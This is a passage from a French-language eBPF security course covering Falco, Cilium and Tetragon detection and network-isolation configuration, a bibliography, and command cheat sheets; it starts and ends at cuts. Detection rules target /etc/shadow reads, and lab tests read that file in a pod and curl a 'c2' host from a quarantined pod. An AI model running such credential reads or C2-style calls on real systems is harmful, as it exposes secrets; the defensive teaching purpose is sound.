    cmdline=%proc.cmdline file=%fd.name
    container=%container.name image=%container.image.repository)
  priority: WARNING
  tags: [filesystem, mitre_credential_access]
  exceptions:
    - name: lab_trusted_reader
      fields: [proc.name, container.name]
      comps: [=, =]
      values:
        - [legit-cat, lab-falco]
```

Valeurs Helm associées (adapter la version de la chart) :

```yaml
driver:
  kind: modern_ebpf
tty: true
falco:
  json_output: true
  priority: debug
customRules:
  lab-rules.yaml: |-
    - rule: Lab Read Sensitive File
      desc: Lecture de /etc/shadow dans un conteneur de laboratoire
      condition: >
        evt.type in (open, openat, openat2)
        and evt.is_open_read=true
        and fd.name=/etc/shadow
        and container
      output: >
        Sensitive file read (user=%user.name process=%proc.name
        cmdline=%proc.cmdline file=%fd.name
        container=%container.name image=%container.image.repository)
      priority: WARNING
      tags: [filesystem, mitre_credential_access]
      exceptions:
        - name: lab_trusted_reader
          fields: [proc.name, container.name]
          comps: [=, =]
          values:
            - [legit-cat, lab-falco]
```

Vérifications :

```bash
kubectl -n falco logs ds/falco -c falco --tail=100 | grep -iE 'lab-rules|loading rules|error' || true
kubectl exec -n lab-falco <pod> -- cat /etc/shadow >/dev/null; echo "exit=$?"
# Attendu : alerte Lab Read Sensitive File, exit=0 (non-blocage)
```

### B.8.5 Cilium — politique L3/L4 en allow-list

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: lab-api-allow-client
  namespace: lab
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
```

Vérifications :

```bash
kubectl -n lab get cnp lab-api-allow-client -o yaml
cilium endpoint list | grep -i api || true
kubectl -n lab exec client -- curl -s -o /dev/null -w 'client=%{http_code}\n' http://api/
kubectl -n lab exec intruder -- curl -s -m 5 http://api/ || echo "refuse"
hubble observe --namespace lab --verdict DROPPED --last 20
```

### B.8.6 Cilium — L7 HTTP et DNS ciblés

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: lab-api-allow-get-root
  namespace: lab
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
          rules:
            http:
              - method: GET
                path: "/"
---
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: lab-client-egress
  namespace: lab
spec:
  endpointSelector:
    matchLabels:
      app: client
  egress:
    - toEndpoints:
        - matchLabels:
            "k8s:io.kubernetes.pod.namespace": kube-system
            "k8s-app": kube-dns
      toPorts:
        - ports:
            - port: "53"
              protocol: UDP
          rules:
            dns:
              - matchPattern: "*.lab.svc.cluster.local."
    - toEndpoints:
        - matchLabels:
            app: api
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
```

Vérifications :

```bash
kubectl -n lab exec client -- curl -s -o /dev/null -w 'GET_root=%{http_code}\n' http://api/
kubectl -n lab exec client -- curl -s -o /dev/null -w 'GET_admin=%{http_code}\n' http://api/admin
kubectl -n lab exec client -- curl -s -o /dev/null -w 'POST_root=%{http_code}\n' -X POST http://api/
kubectl -n lab exec client -- nslookup api.lab.svc.cluster.local
kubectl -n lab exec client -- nslookup example.com || echo "DNS_externe_refuse"
hubble observe --namespace lab --type l7 --last 20
hubble observe --namespace lab --protocol DNS --last 20
hubble observe --namespace lab --verdict DROPPED --last 30
```

### B.8.7 Kubernetes — `NetworkPolicy` standard (si Cilium n'est pas le CNI ou pour un portage)

```yaml
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: lab-api-allow-client-l3l4
  namespace: lab
spec:
  podSelector:
    matchLabels:
      app: api
  policyTypes:
    - Ingress
  ingress:
    - from:
        - podSelector:
            matchLabels:
              app: client
      ports:
        - protocol: TCP
          port: 80
```

> **Piège**
> `NetworkPolicy` est une allow-list L3/L4 pour le trafic sélectionné ; elle n'offre ni identité Cilium, ni L7, ni DNS par nom. Vérifiez que votre CNI l'implémente réellement et testez avec un flux autorisé et un flux refusé. Une politique `Ingress` seule ne restreint pas l'egress.

### B.8.8 Quarantaine réseau d'un pod (sans suppression)

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: quarantine-attacker
  namespace: ir-lab
spec:
  endpointSelector:
    matchLabels:
      quarantine: "true"
  ingress: []
  egress: []
```

```bash
kubectl -n ir-lab label pod attacker quarantine=true --overwrite
kubectl -n ir-lab apply -f quarantine.yaml
kubectl -n ir-lab get pod attacker -o wide
kubectl -n ir-lab exec attacker -- curl -s -m 3 http://c2/ || echo "egress_bloque=$?"
hubble observe --namespace ir-lab --verdict DROPPED --last 30
# Retrait du confinement
kubectl -n ir-lab delete cnp quarantine-attacker
kubectl -n ir-lab label pod attacker quarantine-
```

> **Piège**
> Vérifiez que le label `quarantine=true` n'est pas partagé par d'autres pods avant d'appliquer la politique ; sinon, la quarantaine couperait des flux légitimes. Le pod reste `Running` : la couche inscriptible et la mémoire sont préservées pour l'investigation.

### B.8.9 Tetragon — règle d'observation d'accès fichier et réseau

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-file-observe
spec:
  kprobes:
    - call: "security_file_permission"
      syscall: false
      return: true
      args:
        - index: 0
          type: "file"
        - index: 1
          type: "int"
      returnArg:
        index: 0
        type: "int"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/etc/shadow"]
            - index: 1
              operator: "Equal"
              values: ["4"]
          matchActions:
            - action: Post
```

> **Piège**
> `MAY_READ` vaut `4` sur les noyaux Linux courants ; le chemin résolu peut différer dans une image overlay. Plusieurs événements peuvent être émis pour une même lecture (lectures partielles). Vérifiez le volume avant d'activer en production.

# Annexe C — Bibliographie et sources primaires

Cette annexe regroupe les sources officielles à privilégier pour approfondir le cours et vérifier les comportements avant un TP ou un déploiement. Les URL pointent vers des domaines et des chemins stables connus à la rédaction ; les versions, les noms d'options et les formats d'événements évoluent : consultez la documentation de la version installée et notez-la dans vos rapports.

> **Méthode de vérification**
> Avant de citer une source dans un dossier d'audit ou une règle de production, vérifiez la version du composant, la date de consultation et, si possible, l'empreinte du document ou du dépôt (commit, tag, version de chart). Une URL valide ne garantit pas que le comportement décrit correspond à votre version. Pour les règlements, référez-vous au texte officiel et faites valider votre lecture par le juridique et la conformité.

## C.1 eBPF, noyau Linux et outils bas niveau

| Sujet | Source primaire | Usage dans le cours |
|---|---|---|
| Portail eBPF | https://ebpf.io/ | Vue d'ensemble de l'écosystème, des projets et des ressources ; à compléter par la documentation noyau. |
| Documentation noyau BPF | https://docs.kernel.org/bpf/ | Référence de base sur les types de programmes, maps, helpers, BTF et verifier. |
| Verifier BPF | https://docs.kernel.org/bpf/verifier.html | Comprendre les règles de sûreté, les journaux de rejet et les limites de complexité. |
| BTF | https://docs.kernel.org/bpf/btf.html | Format des types, génération de `vmlinux.h`, lien avec CO-RE et `bpftool`. |
| Libbpf et CO-RE | https://docs.kernel.org/bpf/libbpf/ | Chargement, relocations CO-RE, conventions de compilation. |
| BPF LSM | https://docs.kernel.org/bpf/prog_lsm.html | Hooks LSM en eBPF, configuration `CONFIG_BPF_LSM`, `lsm=...,bpf` et sémantique de retour. |
| Appel système `bpf(2)` | https://man7.org/linux/man-pages/man2/bpf.2.html | Commandes `BPF_PROG_LOAD`, `BPF_MAP_CREATE`, `BPF_LINK_CREATE`, codes d'erreur. |
| Documentation noyau | https://docs.kernel.org/ | Point d'entrée pour les sous-systèmes, cgroups, namespaces, sécurité et réseau. |
| Dépôt noyau Linux | https://github.com/torvalds/linux | Code source de référence, documentation `Documentation/bpf`, fichiers `tools/bpf`. |
| Site noyau | https://www.kernel.org/ | Versions stables, signatures et informations de release. |
| `bpftool` | https://github.com/libbpf/bpftool | Documentation des sous-commandes `prog`, `map`, `btf`, `link`, `feature`, `cgroup`, `net`. |
| libbpf | https://github.com/libbpf/libbpf | Code source, exemples, journaux de chargement et gestion CO-RE. |
| Documentation libbpf | https://libbpf.readthedocs.io/ | API et guides de chargement des objets BPF. |
| `bpftrace` — documentation | https://bpftrace.org/docs/ | Langage de sondes, variables intégrées, fonctions d'agrégation, exemples. |
| `bpftrace` — dépôt | https://github.com/bpftrace/bpftrace | Notes de version, compatibilité des sondes, exemples et tests. |
| BCC — dépôt | https://github.com/iovisor/bcc | Outils, tutoriels, bibliothèque et dépendances selon les distributions. |
| BCC — liste des outils | https://github.com/iovisor/bcc/blob/master/docs/tools.md | Description des outils `execsnoop`, `opensnoop`, `runqlat`, `tcpconnect`, etc. |

## C.2 Cilium, Tetragon et Hubble

| Sujet | Source primaire | Usage dans le cours |
|---|---|---|
| Cilium — documentation | https://docs.cilium.io/ | Installation, datapath, politiques, identités, chiffrement, observabilité. |
| Cilium — guide BPF | https://docs.cilium.io/en/stable/reference-guides/bpf/ | Cartographie des programmes eBPF utilisés par Cilium et référence technique. |
| Cilium — Hubble | https://docs.cilium.io/en/stable/observability/hubble/ | Activation, CLI, API, export des flux et métriques. |
| Cilium — dépôt | https://github.com/cilium/cilium | Code source, notes de version, compatibilités Kubernetes et noyau. |
| Hubble — dépôt | https://github.com/cilium/hubble | CLI Hubble, API et évolutions du format des flux. |
| Tetragon — documentation | https://tetragon.io/docs/ | Installation, architecture, événements, politiques et exploitation. |
| Tetragon — `TracingPolicy` | https://tetragon.io/docs/concepts/tracing-policy/ | Structure des politiques, hooks, arguments et sémantique. |
| Tetragon — sélecteurs | https://tetragon.io/docs/concepts/tracing-policy/selectors/ | `matchArgs`, `matchBinaries`, `matchPIDs`, `matchWorkloads`, etc. |
| Tetragon — enforcement | https://tetragon.io/docs/concepts/enforcement/ | Actions `Sigkill`, `Signal`, `Override`, limites et prérequis noyau. |
| Tetragon — dépôt | https://github.com/cilium/tetragon | Code source, versions, changelog et exemples. |
| Tetragon — exemples de politiques | https://github.com/cilium/tetragon/tree/main/examples/tracingpolicy | Modèles officiels, y compris observation, fichier, réseau et enforcement. |

## C.3 Falco et réponse

| Sujet | Source primaire | Usage dans le cours |
|---|---|---|
| Falco — documentation | https://falco.org/docs/ | Installation, configuration, règles, sorties et métriques. |
| Falco — sources d'événements noyau | https://falco.org/docs/concepts/event-sources/kernel/ | Drivers `modern_ebpf`, `kmod`, `auto`, prérequis BTF et noyau. |
| Falco — règles | https://falco.org/docs/concepts/rules/ | Syntaxe des règles, conditions, sorties, priorités et chargement. |
| Falco — exceptions | https://falco.org/docs/concepts/rules/exceptions/ | Blocs `exceptions`, `fields`, `comps`, `values`, surcharges et bonnes pratiques. |
| Falco — dépôt | https://github.com/falcosecurity/falco | Code source, notes de version, ruleset par défaut et changelog. |
| Charts Falco | https://github.com/falcosecurity/charts/tree/master/charts/falco | Valeurs Helm, `customRules`, `driver.kind`, `tty`, ressources et métriques. |
| Falcosidekick | https://github.com/falcosecurity/falcosidekick | Routage des alertes vers les systèmes externes et intégrations. |
| Falco Talon | https://github.com/falcosecurity/falco-talon | Réponse automatisée à partir des alertes ; périmètre et limites. |

## C.4 Kubernetes, conteneurs et sécurité de la plateforme

| Sujet | Source primaire | Usage dans le cours |
|---|---|---|
| Kubernetes — sécurité | https://kubernetes.io/docs/concepts/security/ | Vue d'ensemble de la sécurité des pods, du cluster et des menaces. |
| Kubernetes — Pod Security Standards | https://kubernetes.io/docs/concepts/security/pod-security-standards/ | Profils `privileged`, `baseline`, `restricted` et labels de namespace. |
| Kubernetes — NetworkPolicy | https://kubernetes.io/docs/concepts/services-networking/network-policies/ | Modèle L3/L4 standard, sélecteurs de pods et namespaces, limites. |
| Kubernetes — Security Context | https://kubernetes.io/docs/tasks/configure-pod-container/security-context/ | Capacités, utilisateur, seccomp et options de sécurité des conteneurs. |
| Kubernetes — RBAC | https://kubernetes.io/docs/reference/access-authn-authz/rbac/ | Roles, ClusterRoles, bindings et bonnes pratiques de moindre privilège. |
| Kubernetes — documentation | https://kubernetes.io/docs/ | Point d'entrée pour l'audit, l'admission, les Services et les workloads. |
| kind | https://kind.sigs.k8s.io/ | Clusters Kubernetes de laboratoire, configuration réseau et nœuds. |
| Helm — documentation | https://helm.sh/docs/ | Installation, valeurs, historique et rollback des charts. |
| OCI | https://opencontainers.org/ | Spécifications ouvertes des images et des runtimes de conteneurs. |
| Spécification image OCI | https://github.com/opencontainers/image-spec | Format des images, manifests, digests et couches. |
| Spécification runtime OCI | https://github.com/opencontainers/runtime-spec | Configuration d'exécution, namespaces, capacités, seccomp et montages. |
| containerd | https://github.com/containerd/containerd | Runtime de conteneurs, intégration CRI et outils associés. |
| cri-tools (`crictl`) | https://github.com/kubernetes-sigs/cri-tools | Inspection des pods, conteneurs, images et journaux via CRI. |
| Seccomp | https://man7.org/linux/man-pages/man2/seccomp.2.html | Filtres d'appels système, modes et pièges de configuration. |
| Capacités Linux | https://man7.org/linux/man-pages/man7/capabilities.7.html | Définition des capacités, héritage et risques. |
| Namespaces Linux | https://man7.org/linux/man-pages/man7/namespaces.7.html | Types de namespaces et portée d'isolation. |
| Cgroups Linux | https://man7.org/linux/man-pages/man7/cgroups.7.html | Hiérarchies cgroup v1/v2, rattachement et délégation. |
| SPIFFE | https://spiffe.io/ | Identité de workload, SVID, mTLS et intégration avec les plateformes. |
| SPIFFE — spécification et dépôt | https://github.com/spiffe/spiffe | Standards, spécifications et exemples. |
| SPIRE | https://github.com/spiffe/spire | Implémentation de référence pour la délivrance de SVID. |
| OpenTelemetry — documentation | https://opentelemetry.io/docs/ | Collecte, transformation et export des métriques, traces et logs. |
| OpenTelemetry Collector | https://opentelemetry.io/docs/collector/ | Pipelines, processeurs, files et export. |
| OpenTelemetry Collector — dépôt | https://github.com/open-telemetry/opentelemetry-collector | Code source, versions et composants. |
| Prometheus — documentation | https://prometheus.io/docs/ | Métriques, requêtes PromQL, alerting et rétention. |

## C.5 Menaces, conformité et référentiels

| Sujet | Source primaire | Usage dans le cours |
|---|---|---|
| MITRE ATT&CK | https://attack.mitre.org/ | Base de tactiques et techniques, matrice Entreprise et conteneurs. |
| MITRE ATT&CK — conteneurs | https://attack.mitre.org/matrices/enterprise/containers/ | Cartographie des techniques spécifiques aux conteneurs. |
| NIST SP 800-61 Rev. 3 | https://csrc.nist.gov/pubs/sp/800/61/r3/final | Gestion des incidents, préparation, détection, réponse et amélioration. |
| NIST SP 800-190 | https://csrc.nist.gov/pubs/sp/800/190/final | Sécurité des systèmes de conteneurs et recommandations. |
| CNCF | https://www.cncf.io/ | Fondation hébergeant Cilium, Falco, Tetragon et de nombreux projets cloud native. |
| CNCF — projets | https://www.cncf.io/projects/ | Statut, maturité et périmètre des projets. |
| CNCF Landscape | https://landscape.cncf.io/ | Cartographie de l'écosystème ; utile pour situer les outils. |
| DORA — EIOPA | https://www.eiopa.europa.eu/digital-operational-resilience-act-dora_en | Présentation du règlement sur la résilience opérationnelle numérique. |
| DORA — texte officiel | https://eur-lex.europa.eu/eli/reg/2022/2554/oj | Règlement (UE) 2022/2554, à lire avec les actes délégués et normes techniques applicables. |
| NIS2 — Commission européenne | https://digital-strategy.ec.europa.eu/en/policies/nis2-directive | Présentation de la directive NIS2 et de sa mise en oeuvre. |
| NIS2 — texte officiel | https://eur-lex.europa.eu/eli/dir/2022/2555/oj | Directive (UE) 2022/2555. |

## C.6 Sources complémentaires utiles

| Sujet | Source primaire | Usage dans le cours |
|---|---|---|
| Documentation Debian | https://www.debian.org/doc/ | Paquets, noyaux et outils de laboratoire selon la version. |
| Documentation Ubuntu | https://documentation.ubuntu.com/ | Noyaux, BTF, paquets et configuration système. |
| Documentation Red Hat Enterprise Linux | https://docs.redhat.com/ | Outils `bpftool`/`bpftrace`, eBPF et durcissement, selon abonnement. |
| systemd | https://www.freedesktop.org/wiki/Software/systemd/ | Units, cgroups, `systemd-run` et confinement de services. |
| `tc` / traffic control | https://man7.org/linux/man-pages/man8/tc.8.html | Attachement TC et notions de qdisc/class. |
| `iptables` / `nftables` | https://www.netfilter.org/ | Comparaison avec les datapaths eBPF et dépannage réseau. |

> **Sources à ne pas citer comme primaires**
> Les articles de blog, comparatifs commerciaux et résumés de fournisseurs peuvent aider à comprendre, mais ne remplacent pas la documentation officielle, le code source de la version installée ni le texte réglementaire. Pour un dossier d'audit, citez la version, l'URL, la date de consultation et, quand c'est possible, le commit ou le tag du dépôt.

# Annexe D — Aide-mémoire des commandes

Cet aide-mémoire regroupe les commandes employées dans les modules et les TP, avec les options utiles au diagnostic. Les sorties, les noms de champs et les options varient selon les versions : vérifiez le contexte, la version du noyau et les versions des outils avant de conclure. Sauf mention contraire, les commandes eBPF supposent `root` ou `sudo` dans un laboratoire dédié.

> **Règles de prudence**
> Ne supprimez jamais un programme ou une map eBPF que vous n'avez pas créés : `bpftool` affiche aussi ceux de Cilium, Falco, Tetragon, kube-proxy ou du réseau de l'hôte. Ne détruisez pas un pod ou un namespace avant d'avoir collecté et hashé les preuves utiles. Les commandes `kubectl delete`, `helm uninstall`, `kind delete` et les politiques d'enforcement sont destructives ou bloquantes : vérifiez le contexte et le périmètre.

## D.1 Diagnostic du noyau, BTF et des capacités

```bash
uname -r
uname -m
cat /etc/os-release

# BTF et configuration noyau
test -r /sys/kernel/btf/vmlinux && ls -lh /sys/kernel/btf/vmlinux
cat /sys/kernel/security/lsm 2>/dev/null || true
stat -fc %T /sys/fs/cgroup

# Paramètres et capacités
cat /proc/sys/kernel/unprivileged_bpf_disabled
ulimit -l
capsh --print 2>/dev/null | head -20 || grep Cap /proc/self/status

# Options noyau (selon disponibilité)
grep -E 'CONFIG_(DEBUG_INFO_BTF|BPF_SYSCALL|BPF_JIT|BPF_EVENTS|BPF_LSM|BPF_KPROBE_OVERRIDE|NET_CLS_BPF|NET_ACT_BPF)' /boot/config-$(uname -r) 2>/dev/null || true
zgrep -E 'CONFIG_(DEBUG_INFO_BTF|BPF_SYSCALL|BPF_LSM)' /proc/config.gz 2>/dev/null || true

# Points de montage utiles
mount | grep -E 'bpf|tracefs' || true
ls -l /sys/fs/bpf 2>/dev/null || true
```

**Lecture rapide** : `/sys/kernel/btf/vmlinux` absent bloque CO-RE, `fentry`/`fexit` et la sonde `modern_ebpf` ; `unprivileged_bpf_disabled=2` est le réglage durci attendu ; `lsm` doit contenir `bpf` pour BPF LSM ; `cgroup2fs` confirme cgroup v2.

## D.2 `bpftool`

```bash
sudo bpftool version

# Programmes
sudo bpftool prog list
sudo bpftool prog show id <ID>
sudo bpftool prog dump xlated id <ID>
sudo bpftool prog dump jited id <ID>
sudo bpftool prog tracelog 2>/dev/null | head

# Maps et liens
sudo bpftool map list
sudo bpftool map show id <ID>
sudo bpftool map dump id <ID>
sudo bpftool link list

# BTF
sudo bpftool btf dump file /sys/kernel/btf/vmlinux format c | head -20
sudo bpftool btf dump file /sys/kernel/btf/vmlinux format raw | grep -m1 "STRUCT 'task_struct'"

# Capacités eBPF du noyau
sudo bpftool feature probe kernel 2>/dev/null | head -80

# Réseau, cgroup
sudo bpftool net show
sudo bpftool cgroup tree 2>/dev/null | head -40

# Épinglage dans bpffs (lecture)
sudo bpftool prog list 2>/dev/null | head
ls -l /sys/fs/bpf 2>/dev/null || true
```

**Pièges** : `bpftool prog list` est en lecture seule et sans risque ; ne lancez pas `bpftool prog delete` ni `bpftool map delete` sur un identifiant inconnu. `prog dump xlated` montre le bytecode vérifié ; `jited` peut être vide si le JIT est désactivé ou masqué. `feature probe` liste les helpers et types disponibles sur ce noyau : utilisez-le avant d'accuser votre programme.

## D.3 `bpftrace`

```bash
bpftrace --version
sudo bpftrace -l 'tracepoint:syscalls:*open*'
sudo bpftrace -l 'tracepoint:sched:*'
sudo bpftrace -l 'kprobe:tcp_*' | head

# Exécutions de processus
sudo bpftrace -e '
tracepoint:syscalls:sys_enter_execve
{
  printf("%-6d %-16s %s\n", pid, comm, str(args->filename));
}'

# Ouvertures de fichiers filtrées dans le noyau
sudo bpftrace -e '
tracepoint:syscalls:sys_enter_openat /comm == "cat"/
{
  printf("%d %s flags=%d\n", pid, str(args->filename), args->flags);
}'

# Comptage agrégé (pas de printf par événement)
sudo bpftrace -e '
tracepoint:syscalls:sys_enter_openat /comm == "lab-openbench"/
{
  @opens = count();
}'

# Histogramme et agrégation par processus
sudo bpftrace -e '
tracepoint:syscalls:sys_enter_openat
{
  @[comm] = count();
}'
sudo bpftrace -e '
kprobe:tcp_connect
{
  @[comm] = count();
}'

# Capturer le temps d'une commande et afficher les maps à la fin
sudo bpftrace -c 'python3 /tmp/lab-open.py' -e '
tracepoint:syscalls:sys_enter_openat /str(args->filename) == "/dev/null"/
{
  @opens = count();
}'

# Test positif/négatif de chargement
sudo bpftrace -e 'BEGIN { printf("bpftrace ok\n"); }'
sudo -u nobody bpftrace -e 'BEGIN { printf("test\n"); }' 2>&1 || true
```

**Pièges** : au moment de `sys_enter_execve`, `comm` est souvent encore le shell parent ; filtrez sur le chemin (`args->filename`) ou le PID/cgroup. Selon la libc et la version, l'ouverture peut passer par `open`, `openat` ou `openat2` : vérifiez avec `bpftrace -l`. Un `printf` par événement sur un appel chaud sature le ring buffer et mesure surtout le transport ; préférez `count()`/`hist()`. Syntaxe et variables intégrées dépendent de la version de `bpftrace`.

## D.4 `kubectl`

```bash
kubectl config current-context
kubectl cluster-info
kubectl get nodes -o wide
kubectl get pods -A -o wide
kubectl get ns --show-labels

# Pods, labels, UID, conteneurs
kubectl -n <ns> get pods --show-labels
kubectl -n <ns> get pod <pod> -o wide
kubectl -n <ns> get pod <pod> -o yaml
kubectl -n <ns> get pod <pod> -o jsonpath='{.metadata.uid}{"\n"}'
kubectl -n <ns> get pod <pod> -o jsonpath='{.status.containerStatuses[*].containerID}{"\n"}'
kubectl -n <ns> describe pod <pod>

# Journaux et exécution
kubectl -n <ns> logs <pod> --all-containers --timestamps --tail=200
kubectl -n <ns> logs -f <pod> -c <conteneur>
kubectl -n <ns> logs <pod> --previous --tail=200 2>/dev/null || true
kubectl -n <ns> exec <pod> -- sh -c 'id; cat /etc/hostname'

# Événements
kubectl -n <ns> get events --sort-by=.metadata.creationTimestamp

# Déploiements, rollouts et DaemonSets
kubectl -n <ns> rollout status deployment/<nom> --timeout=120s
kubectl -n <ns> rollout history deployment/<nom>
kubectl -n <ns> get ds -o wide
kubectl -n <ns> describe ds <nom>

# CRD et politiques
kubectl get crd | grep -iE 'tracingpolicy|cilium'
kubectl get tracingpolicy
kubectl get tracingpolicynamespaced -A
kubectl -n <ns> get tracingpolicynamespaced
kubectl describe tracingpolicy <nom>
kubectl get cnp -A
kubectl get ccnp 2>/dev/null || true
kubectl get networkpolicy -A

# Identités et droits
kubectl -n <ns> get sa
kubectl -n <ns> describe sa <sa>
kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa>

# Vérification des politiques avant application
kubectl apply --dry-run=server -f <manifest.yaml>
kubectl diff -f <manifest.yaml> || true
```

**Pièges** : un pod `Running` ne prouve pas que le CNI, Hubble ou l'agent de sécurité fonctionnent ; vérifiez les DaemonSets, les endpoints Cilium, les logs et un test positif. `kubectl exec` passe par l'API et kubelet et peut rester disponible même si le réseau du pod est confiné. Un nom de pod est recyclé lors d'une recréation : utilisez le pod UID pour corréler.

## D.5 Résolution PID / cgroup / conteneur / pod

```bash
# PID hôte et cgroup
PID=<pid_hote>
cat /proc/$PID/cgroup
awk '{print $22}' /proc/$PID/stat
tr '\0' ' ' < /proc/$PID/cmdline; echo
ls -l /proc/$PID/ns

# Depuis un nœud kind (ou un nœud avec crictl configuré)
docker exec <nom-noeud-kind> crictl ps -a
docker exec <nom-noeud-kind> crictl pods
CID=$(docker exec <nom-noeud-kind> crictl ps -a --name <conteneur> -q | head -1)
docker exec <nom-noeud-kind> crictl inspect "$CID" | jq -r '.info.pid, .info.runtimeSpec.metadata.name' 2>/dev/null
docker exec <nom-noeud-kind> crictl logs --tail=100 "$CID"

# ctr (containerd, namespace k8s.io)
sudo ctr -n k8s.io containers list
sudo ctr -n k8s.io tasks list
sudo ctr -n k8s.io images ls
sudo ctr -n k8s.io containers info <id> | head -40

# crictl sur l'hôte si le runtime est configuré
sudo crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps -a
sudo crictl ps -a
sudo crictl inspect <id> | jq '.info.pid' 2>/dev/null
sudo crictl inspecti <image> | jq '.status.repoTags' 2>/dev/null
sudo crictl logs --tail=100 <id>
```

**Pièges** : le PID dans un namespace de conteneur n'est pas le PID hôte ; `crictl` et `ctr` ne montrent pas la même chose (pods Kubernetes d'un côté, conteneurs containerd de l'autre). Le `containerID` de Kubernetes est préfixé (`containerd://...`) : retirez le préfixe avant de le passer à `crictl`. Pour un pod kind, les commandes `crictl` s'exécutent dans le nœud (souvent via `docker exec`).

## D.6 Cilium et Hubble

```bash
# État et configuration
cilium status
cilium status --wait
cilium config view | grep -Ei 'kube-proxy|tunnel|encryption|hubble|identity|identity'
cilium endpoint list
cilium endpoint get <id>
cilium service list
cilium policy get
cilium connectivity test 2>/dev/null || true

# Hubble : relay et observation
cilium hubble port-forward >/dev/null 2>&1 &
sleep 1
hubble status
hubble observe --namespace <ns> --last 20
hubble observe --namespace <ns> --verdict DROPPED --last 50
hubble observe --namespace <ns> --protocol DNS --last 30
hubble observe --namespace <ns> --type l7 --last 30
hubble observe --namespace <ns> --follow
hubble observe --namespace <ns> -o json --last 20 | jq .
hubble observe --help

# Chiffrement
cilium status | grep -iE 'encryption|wireguard|ipsec' || true
docker exec <nom-noeud-kind-worker> ip -d link show cilium_wg0 2>/dev/null || true
ip xfrm state 2>/dev/null | head -20 || true

# Dépannage
kubectl -n kube-system get pods -l k8s-app=cilium -o wide
kubectl -n kube-system logs ds/cilium -c cilium-agent --tail=100
kubectl get ciliumendpoints -A -o wide
```

**Pièges** : sans port-forward ou relay joignable, `hubble observe` peut ne voir qu'un nœud ou rien ; vérifiez d'abord `hubble status`. `--protocol DNS` et `--type l7` ne montrent du détail que si la visibilité correspondante est active. Les politiques Cilium se cumulent (union) : une politique plus ancienne peut autoriser ce que vous croyez bloquer. `cilium policy get` aide à relire l'état effectif ; vérifiez aussi les `NetworkPolicy` Kubernetes.

## D.7 Falco

```bash
# Installation et cycle de vie (adapter la version de la chart)
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
helm show values falcosecurity/falco | head -80
helm install falco falcosecurity/falco -n falco --create-namespace -f values.yaml
helm upgrade falco falcosecurity/falco -n falco -f values.yaml
helm history falco -n falco
helm rollback falco <revision> -n falco
helm uninstall falco -n falco

# État et journaux
kubectl -n falco get pods -o wide
kubectl -n falco rollout status ds/falco --timeout=180s
kubectl -n falco logs ds/falco -c falco --tail=120
kubectl -n falco logs -f -l app.kubernetes.io/name=falco -c falco
kubectl -n falco logs ds/falco -c falco --tail=300 | grep -iE 'driver|modern|loading rules|lab-rules|error|drop' || true

# Validation d'un fichier de règles (selon version et chemin dans l'image)
kubectl -n falco exec ds/falco -c falco -- falco --validate /etc/falco/rules.d/lab-rules.yaml 2>&1 || true

# Métriques internes (si le webserver Falco est activé ; port à vérifier)
POD=$(kubectl -n falco get pod -l app.kubernetes.io/name=falco -o jsonpath='{.items[0].metadata.name}')
kubectl -n falco port-forward pod/$POD 8765:8765 >/dev/null 2>&1 &
sleep 1
curl -s http://127.0.0.1:8765/metrics | grep -iE 'falco|event|drop|rule' | head -40 || true
kill %1 2>/dev/null || true

# Alertes JSON et test
kubectl -n falco logs ds/falco -c falco --tail=200 | grep -iE 'Lab Read|Sensitive|Shell|WARNING|CRITICAL' || true
```

**Pièges** : `driver.kind=modern_ebpf` exige BTF et un noyau récent ; `kmod` est un repli documenté. `falco.priority` filtre les règles chargées, pas seulement l'affichage. Une exception trop large masque le test positif ; vérifiez le test voisin. Les noms de métriques et le chemin des règles varient selon la chart. Un faible CPU de Falco n'exclut pas des drops si l'export ou stdout est bloqué.

## D.8 Tetragon

```bash
# Installation et état
helm repo add cilium https://helm.cilium.io/
helm repo update
helm install tetragon cilium/tetragon -n kube-system
helm history tetragon -n kube-system
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
kubectl -n kube-system get pods -l app.kubernetes.io/name=tetragon -o wide
kubectl -n kube-system logs ds/tetragon -c tetragon --tail=120
kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=120
kubectl -n kube-system logs ds/tetragon -c export-stdout --follow
kubectl get crd | grep -i tracingpolicy

# Politiques
kubectl get tracingpolicy
kubectl get tracingpolicynamespaced -A
kubectl describe tracingpolicy <nom>
kubectl -n <ns> describe tracingpolicynamespaced <nom>
kubectl apply --dry-run=server -f <politique.yaml>
kubectl delete tracingpolicy <nom>
kubectl -n <ns> delete tracingpolicynamespaced <nom>

# Événements
kubectl exec -n kube-system ds/tetragon -c tetragon -- tetra getevents -o compact --pods <pod>
kubectl exec -n kube-system ds/tetragon -c tetragon -- tetra getevents -o json --pods <pod> | head -c 2000
kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=200 | grep -iE 'process_exec|process_kprobe|process_lsm|error|drop' || true
kubectl exec -n kube-system ds/tetragon -c tetragon -- tetra getevents --help | head -40
```

**Pièges** : `TracingPolicy` est cluster-scoped ; `TracingPolicyNamespaced` exige un namespace et ne couvre pas l'hôte. Un sélecteur sans filtre matche tout. `tetra getevents` lit un flux, pas un historique. `Sigkill` tue le processus courant, pas forcément toute l'arborescence ; `Override` dépend du hook et de la configuration noyau. Vérifiez `kubectl get pods -n kube-system` et les logs `tetragon` si une politique ne se charge pas.

## D.9 Collecte de preuves

```bash
EVID=/tmp/ir-evidence
mkdir -p "$EVID"
date -u +%Y-%m-%dT%H:%M:%SZ | tee "$EVID/collecte_utc.txt"
